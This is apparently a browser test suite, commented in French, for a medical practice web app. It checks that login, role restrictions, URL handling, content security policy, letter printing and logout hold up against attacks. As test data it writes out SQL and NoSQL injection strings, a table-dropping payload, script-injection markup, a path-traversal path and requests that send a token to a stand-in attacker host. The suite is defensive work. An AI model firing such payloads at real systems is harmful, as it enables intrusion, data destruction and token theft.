import assert from 'node:assert/strict';
import { test } from 'node:test';
import { startApp } from '../support/browser.js';

/** Écrits dans la page de connexion, ces textes font entrer dans un site mal protégé. */
const INJECTIONS = [`' OR '1'='1' --`, `admin'--`, `'; DROP TABLE users; --`, `{"$ne": null}`, `" || true || "`, '<script>alert(1)</script>'];

test('connexion : un texte SQL n’est qu’un texte, et n’ouvre rien', async (t) => {
  const { open, server, problems } = await startApp(t);
  const page = await open(null, 'connexion');
  const sent = [];
  page.on('request', (request) => { if (request.url().endsWith('/auth/login')) sent.push(request.postDataJSON()); });
  const submit = page.getByRole('button', { name: 'Se connecter', exact: true });
  for (const [index, text] of INJECTIONS.entries()) {
    // Dans le mot de passe, avec l'adresse d'une personne qui existe et qui est administratrice.
    await page.getByLabel('Adresse e-mail').fill('claire.fontaine@example.be');
    await page.getByLabel('Mot de passe', { exact: true }).fill(text);
    await submit.click();
    await page.getByRole('alert').waitFor();
    assert.equal(sent.length, index + 1);
    assert.deepEqual([typeof sent[index].email, sent[index].password], ['string', text]);
  }
  // Dans l'adresse e-mail : rien ne part au serveur, ou il refuse.
  for (const text of INJECTIONS) {
    await page.getByLabel('Adresse e-mail').fill(text);
    await page.getByLabel('Mot de passe', { exact: true }).fill('x');
    await submit.click();
  }
  await page.waitForTimeout(300);
  assert.equal(new URL(page.url()).pathname, '/connexion');
  assert.equal(await page.evaluate(() => localStorage.getItem('base44_access_token')), null);
  assert.equal(server.events.some(([kind]) => kind === 'FN'), false, 'aucune fonction appelée');
  assert.deepEqual(problems, []);
});

test('taper l’adresse d’une page sans être connecté mène à la connexion, sans rien montrer', async (t) => {
  const { open } = await startApp(t);
  await Promise.all(['Dashboard', 'Patients?patient=helene', 'Utilisateurs', 'Audit', 'Facturation'].map(async (path) => {
    const page = await open(null, path);
    await page.getByRole('button', { name: 'Se connecter', exact: true }).waitFor();
    assert.equal(new URL(page.url()).pathname, '/connexion');
    assert.doesNotMatch(page.url(), /helene/, 'le patient ne figure pas dans l’adresse');
    assert.doesNotMatch(await page.innerText('body'), /Vandamme/);
  }));
});

test('taper l’adresse d’une page interdite à son rôle : refusée, et rien n’est demandé au serveur', async (t) => {
  const { open, server } = await startApp(t);
  const forbidden = { sofia: ['Utilisateurs', 'Audit', 'Statistiques', 'utilisateurs'], tom: ['Utilisateurs'] };
  for (const [person, pages] of Object.entries(forbidden)) {
    for (const path of pages) {
      const page = await open(person, path);
      await page.getByText('Accès restreint').first().waitFor();
      await page.context().close();
    }
  }
  assert.deepEqual(server.events.filter(([kind]) => ['REFUS', 'ERR'].includes(kind)), []);
});

test('adresse inventée, ou tentative de changer de serveur : la session reste ici', async (t) => {
  const { open } = await startApp(t);
  const page = await open('tom', `Dashboard?server_url=${encodeURIComponent('https://pirate.example')}&access_token=claire`);
  await page.getByRole('main').waitFor();
  assert.equal(new URL(page.url()).search, '', 'rien ne reste dans l’adresse');
  const unknown = await open('tom', 'Admin/../secret.json%00');
  assert.equal(await unknown.getByText('Tom Maes').count(), 0);
});

test('le navigateur refuse tout script étranger et tout envoi ailleurs', async (t) => {
  const { open } = await startApp(t);
  const page = await open('tom', 'Dashboard');
  await page.getByRole('main').waitFor();
  const result = await page.evaluate(async () => {
    const blocked = [];
    document.addEventListener('securitypolicyviolation', (event) => blocked.push(event.effectiveDirective));
    const add = (fill) => { const script = document.createElement('script'); fill(script); document.body.append(script); };
    add((script) => { script.textContent = 'window.intrus = true'; });
    add((script) => { script.src = 'https://pirate.example/x.js'; });
    const holder = document.createElement('div');
    holder.innerHTML = '<img src="data:," onerror="window.intrus = true">';
    document.body.append(holder);
    const sent = await fetch('https://pirate.example/?jeton=x').then(() => true, () => false);
    // Dans une minuterie : le pilote du navigateur lève la règle pour le code qu'il exécute lui-même.
    const evaluated = await new Promise((done) => {
      setTimeout(() => { try { done(new Function('return true')()); } catch { done(false); } }, 50);
    });
    await new Promise((done) => { setTimeout(done, 200); });
    return { blocked, sent, evaluated, intrus: Boolean(window.intrus) };
  });
  assert.deepEqual([result.sent, result.evaluated, result.intrus], [false, false, false]);
  assert.ok(result.blocked.filter((name) => name.startsWith('script-src')).length >= 3, result.blocked.join());
  assert.ok(result.blocked.includes('connect-src'));
});

test('une image cachée dans une lettre ne prévient personne de son ouverture', async (t) => {
  const { open } = await startApp(t, { changes: { Letter: [{
    id: 'piege', title: 'Lettre reçue', created_by: 'tom.maes@example.be', created_by_id: 'tom', cabinet_id: 'oak', is_shared: true, settings: { header: false },
    created_date: new Date().toISOString(), updated_date: new Date().toISOString(),
    content_html: '<p>Bonjour</p><img src="https://pirate.example/a.png"><p style="background:\\75rl(https://pirate.example/b.png);--x:url(https://pirate.example/c.png)">Au revoir</p>',
  }] } });
  const page = await open('tom', 'Lettres?lettre=piege');
  const asked = [];
  page.on('request', (request) => { if (request.url().includes('pirate.example')) asked.push(request.url()); });
  await page.context().addInitScript(() => { window.print = () => { window.top.imprime = document.documentElement.outerHTML; }; });
  await page.reload();
  const opened = page.getByRole('textbox', { name: 'Texte de la lettre' });
  if (!await opened.isVisible().catch(() => false)) await page.getByRole('button', { name: /Lettre reçue/ }).click().catch(() => {});
  await opened.getByText('Au revoir').waitFor();
  await page.getByRole('button', { name: 'Imprimer', exact: true }).click();
  await page.getByRole('dialog').getByRole('button', { name: 'Imprimer', exact: true }).click();
  await page.waitForFunction(() => window.imprime);
  assert.doesNotMatch(await page.evaluate(() => window.imprime), /pirate/);
  assert.deepEqual(asked, []);
});

test('se déconnecter pendant un téléchargement : aucun dossier ne revient sur le poste', async (t) => {
  const { open } = await startApp(t);
  const page = await open('tom', 'Dashboard');
  const settings = page.getByRole('button', { name: /^Paramètres :/ }).first();
  await settings.waitFor();
  let late = 0;
  // Tout le réseau est lent : la page vit encore quand la réponse arrive, le temps de fermer la séance.
  await page.context().route(/\/api\//, async (route) => {
    await new Promise((done) => { setTimeout(done, 1500); });
    if (/entities\/Patient(\?|$)/.test(route.request().url())) late += 1;
    await route.fallback().catch(() => {});
  });
  await settings.click();
  await page.getByRole('button', { name: /Visite à domicile/ }).first().click();
  await page.getByRole('button', { name: /élécharger/ }).first().click();
  await page.waitForTimeout(300);
  await page.keyboard.press('Escape');
  const leave = page.getByRole('button', { name: /Se déconnecter/ });
  await page.waitForTimeout(200);
  if (!await leave.count()) await settings.click();
  await leave.first().click();
  await page.waitForURL(/connexion/, { timeout: 20_000 });
  await page.waitForTimeout(2000);
  assert.ok(late > 0, 'une réponse était bien en route');
  const kept = await page.evaluate(async () => {
    if (!(await indexedDB.databases()).some(({ name }) => name === 'medical_app_offline_db')) return 0;
    const db = await new Promise((done, fail) => { const r = indexedDB.open('medical_app_offline_db'); r.onsuccess = () => done(r.result); r.onerror = () => fail(r.error); });
    let rows = 0;
    for (const name of db.objectStoreNames) rows += await new Promise((done) => { const r = db.transaction(name).objectStore(name).count(); r.onsuccess = () => done(r.result); });
    db.close();
    return rows;
  });
  assert.equal(kept, 0);
});
